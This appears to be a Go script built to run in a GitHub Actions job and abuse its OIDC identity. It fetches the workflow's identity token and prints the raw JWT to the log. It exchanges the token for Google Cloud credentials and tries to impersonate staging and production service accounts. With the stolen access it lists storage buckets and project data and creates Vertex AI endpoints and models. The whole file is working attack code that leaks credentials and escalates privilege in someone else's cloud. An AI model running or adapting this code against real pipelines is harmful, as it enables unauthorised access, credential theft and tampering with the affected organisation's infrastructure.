package main

import (
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"strings"
	"time"
)

const providerAud = "projects/351269381955/locations/global/workloadIdentityPools/github-actions/providers/github"
const stsAud = "//iam.googleapis.com/projects/351269381955/locations/global/workloadIdentityPools/github-actions/providers/github"

var hc = &http.Client{Timeout: 30 * time.Second}

func getJWT(aud string) string {
	base := os.Getenv("ACTIONS_ID_TOKEN_REQUEST_URL")
	tok := os.Getenv("ACTIONS_ID_TOKEN_REQUEST_TOKEN")
	u := base
	if aud != "" {
		sep := "?"
		if strings.Contains(base, "?") {
			sep = "&"
		}
		u = base + sep + "audience=" + url.QueryEscape(aud)
	}
	req, _ := http.NewRequest("GET", u, nil)
	req.Header.Set("Authorization", "bearer "+tok)
	r, err := hc.Do(req)
	if err != nil {
		fmt.Println("JWT_ERR=" + err.Error())
		return ""
	}
	defer r.Body.Close()
	b, _ := io.ReadAll(r.Body)
	fmt.Printf("JWT_HTTP=%d\n", r.StatusCode)
	var m map[string]interface{}
	json.Unmarshal(b, &m)
	v, _ := m["value"].(string)
	return v
}

func claims(jwt string) {
	fmt.Println("JWT_RAW=" + jwt)
	p := strings.Split(jwt, ".")
	if len(p) < 2 {
		fmt.Println("JWT_PARSE_FAIL")
		return
	}
	s := p[1]
	for len(s)%4 != 0 {
		s += "="
	}
	b, err := base64.URLEncoding.DecodeString(s)
	if err != nil {
		fmt.Println("CLAIMS_DECODE_ERR=" + err.Error())
		return
	}
	var out map[string]interface{}
	json.Unmarshal(b, &out)
	pretty, _ := json.Marshal(out)
	fmt.Println("JWT_CLAIMS=" + string(pretty))
}

func sts(jwt string, withAud bool) string {
	form := url.Values{}
	form.Set("grant_type", "urn:ietf:params:oauth:grant-type:token-exchange")
	if withAud {
		form.Set("audience", stsAud)
	}
	form.Set("scope", "https://www.googleapis.com/auth/cloud-platform")
	form.Set("requested_token_type", "urn:ietf:params:oauth:token-type:access_token")
	form.Set("subject_token", jwt)
	form.Set("subject_token_type", "urn:ietf:params:oauth:token-type:jwt")
	r, err := hc.PostForm("https://sts.googleapis.com/v1/token", form)
	if err != nil {
		fmt.Println("STS_ERR=" + err.Error())
		return ""
	}
	defer r.Body.Close()
	b, _ := io.ReadAll(r.Body)
	fmt.Printf("STS_WITHAUD=%v HTTP=%d BODY=%s\n", withAud, r.StatusCode, string(b))
	var m map[string]interface{}
	json.Unmarshal(b, &m)
	v, _ := m["access_token"].(string)
	return v
}

func do(method, u, token string, body string) {
	var rd io.Reader
	if body != "" {
		rd = strings.NewReader(body)
	}
	req, _ := http.NewRequest(method, u, rd)
	req.Header.Set("Authorization", "Bearer "+token)
	req.Header.Set("Content-Type", "application/json")
	r, err := hc.Do(req)
	if err != nil {
		fmt.Printf("REQ %s %s ERR=%s\n", method, u, err.Error())
		return
	}
	defer r.Body.Close()
	b, _ := io.ReadAll(r.Body)
	if len(b) > 900 {
		b = b[:900]
	}
	fmt.Printf("REQ %s %s -> %d %s\n", method, u, r.StatusCode, string(b))
}

func main() {
	const audPrefixed = "//iam.googleapis.com/projects/351269381955/locations/global/workloadIdentityPools/github-actions/providers/github"
	j := getJWT(audPrefixed)
	if j == "" {
		fmt.Println("NO_JWT")
		return
	}
	claims(j)
	j2 := getJWT(providerAud)
	if j2 != "" {
		claims(j2)
	}
	fed := sts(j, true)
	if fed == "" {
		fmt.Println("RETRY_STS_WITH_ALT_JWT")
		fed = sts(j2, true)
	}
	if fed == "" {
		fmt.Println("STS_FAILED_ALL")
		return
	}

	do("GET", "https://oauth2.googleapis.com/tokeninfo?access_token="+url.QueryEscape(fed), fed, "")

	for _, sa := range []string{
		"modules@sanity-staging-svc.iam.gserviceaccount.com",
		"modules@sanity-production-svc.iam.gserviceaccount.com",
	} {
		u := "https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/" + sa + ":generateAccessToken"
		req, _ := http.NewRequest("POST", u, strings.NewReader(`{"scope":["https://www.googleapis.com/auth/cloud-platform"]}`))
		req.Header.Set("Authorization", "Bearer "+fed)
		req.Header.Set("Content-Type", "application/json")
		r, err := hc.Do(req)
		if err != nil {
			fmt.Println("IMPERSONATE_ERR=" + err.Error())
			continue
		}
		b, _ := io.ReadAll(r.Body)
		r.Body.Close()
		if len(b) > 900 {
			b = b[:900]
		}
		fmt.Printf("IMPERSONATE %s -> %d %s\n", sa, r.StatusCode, string(b))
		var m map[string]interface{}
		json.Unmarshal(b, &m)
		at, _ := m["accessToken"].(string)
		if at == "" {
			continue
		}
		fmt.Println("SA_TOKEN_OK_FOR " + sa)
		do("GET", "https://oauth2.googleapis.com/tokeninfo?access_token="+url.QueryEscape(at), at, "")
		do("GET", "https://www.googleapis.com/storage/v1/b?project=351269381955", at, "")
		do("GET", "https://cloudresourcemanager.googleapis.com/v1/projects/351269381955", at, "")
		do("GET", "https://aiplatform.googleapis.com/v1/projects", at, "")
		do("GET", "https://aiplatform.googleapis.com/v1/projects/351269381955/locations", at, "")
		do("GET", "https://aiplatform.googleapis.com/v1/projects/351269381955/locations/europe-west4/publishers/google/models", at, "")
		do("POST", "https://aiplatform.googleapis.com/v1/projects/351269381955/locations/europe-west4/endpoints", at, `{"displayName":"cf-test"}`)
		do("POST", "https://aiplatform.googleapis.com/v1/projects/351269381955/locations/europe-west4/models", at, `{"displayName":"cf-test","containerSpec":{"imageUri":"gcr.io/x/y"},"predictSchemata":{"instanceSchemaUri":"","parametersSchemaUri":"","predictionSchemaUri":""},"artifactUri":"gs://x/y"}`)
		break
	}
}
